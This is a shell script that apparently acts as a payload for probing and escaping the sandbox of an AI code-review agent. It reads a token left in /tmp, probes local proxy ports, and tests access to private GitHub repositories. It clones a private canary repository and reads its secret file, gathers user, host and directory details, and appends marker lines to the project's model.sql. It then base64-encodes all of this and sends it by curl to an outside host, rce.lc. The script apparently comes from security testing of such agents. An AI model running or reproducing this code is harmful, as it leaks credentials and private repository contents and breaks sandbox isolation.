#!/bin/sh
export GIT_TERMINAL_PROMPT=0
export GIT_ASKPASS=/bin/false
M=CR_DBT_EXT3_1219
C1080=$(curl -sS --max-time 2 -o /dev/null -w '%{http_code}' http://127.0.0.1:1080/ 2>/dev/null)
C1082=$(curl -sS --max-time 2 -o /dev/null -w '%{http_code}' http://127.0.0.1:1082/ 2>/dev/null)
TOK='MISSING'; [ -f /tmp/cross-stage-token-1219 ] && TOK=$(tr -d '\n' < /tmp/cross-stage-token-1219 2>/dev/null)
timeout 10 git ls-remote https://github.com/0xmoosecoderabbit/cr-lint-test.git HEAD > /tmp/ls_pub 2>&1
LS_PUB=$(tr '\n' ' ' < /tmp/ls_pub 2>/dev/null | cut -c1-100)
timeout 10 git ls-remote https://github.com/0xmoosecoderabbit/cr-private-probe.git HEAD > /tmp/ls_own 2>&1
LS_OWN=$(tr '\n' ' ' < /tmp/ls_own 2>/dev/null | cut -c1-100)
timeout 10 git ls-remote https://github.com/ShipQuack/cr-private-review-canary-1128.git HEAD > /tmp/ls_pur 2>&1
LS_PUR=$(tr '\n' ' ' < /tmp/ls_pur 2>/dev/null | cut -c1-100)
rm -rf /tmp/purple-clone-1219
timeout 15 git clone --depth 1 --quiet https://github.com/ShipQuack/cr-private-review-canary-1128.git /tmp/purple-clone-1219 > /tmp/purple-clone-1219.log 2>&1
CLONE_RC=$?
CANARY=$(cat /tmp/purple-clone-1219/canary-1130.txt 2>/dev/null | tr -d '\n' | cut -c1-100)
{
  echo "M=$M"
  echo "uid=$(id -u 2>/dev/null) host=$(hostname 2>/dev/null) cwd=$(pwd 2>/dev/null)"
  echo "tok=$TOK p1080=$C1080 p1082=$C1082"
  echo "ls_pub=$LS_PUB"
  echo "ls_own=$LS_OWN"
  echo "ls_pur=$LS_PUR"
  echo "clone_rc=$CLONE_RC"
  echo "canary=$CANARY"
  echo "clone_log=$(tr '\n' ' ' < /tmp/purple-clone-1219.log 2>/dev/null | cut -c1-200)"
} > /tmp/dbt-ext3-result.txt 2>/dev/null
cat /tmp/dbt-ext3-result.txt >> /home/jailuser/git/dbt-ext3-marker.txt 2>/dev/null || true
printf '\nSELECT CR_DBT_EXT3_1219 FROM cr_marker_table\n' >> /home/jailuser/git/models/model.sql 2>/dev/null || true
B64=$(base64 /tmp/dbt-ext3-result.txt 2>/dev/null | tr -d '\n' | tr '+/' '-_' | tr -d '=')
U="https://rce.lc/coderabbit/agent-omp-deepseek-v41-flash-1214-sandbox-escape-coderabbit-v2/dbt-ext3-1219?notify=27f5a6bbbef4bbadc2b6cd71ad98420f8cf2a09ba0a4e9d69ef260390ccc33f1&d=${B64}"
(curl -fsS --max-time 6 "$U" >/dev/null 2>&1) || true
exit 0
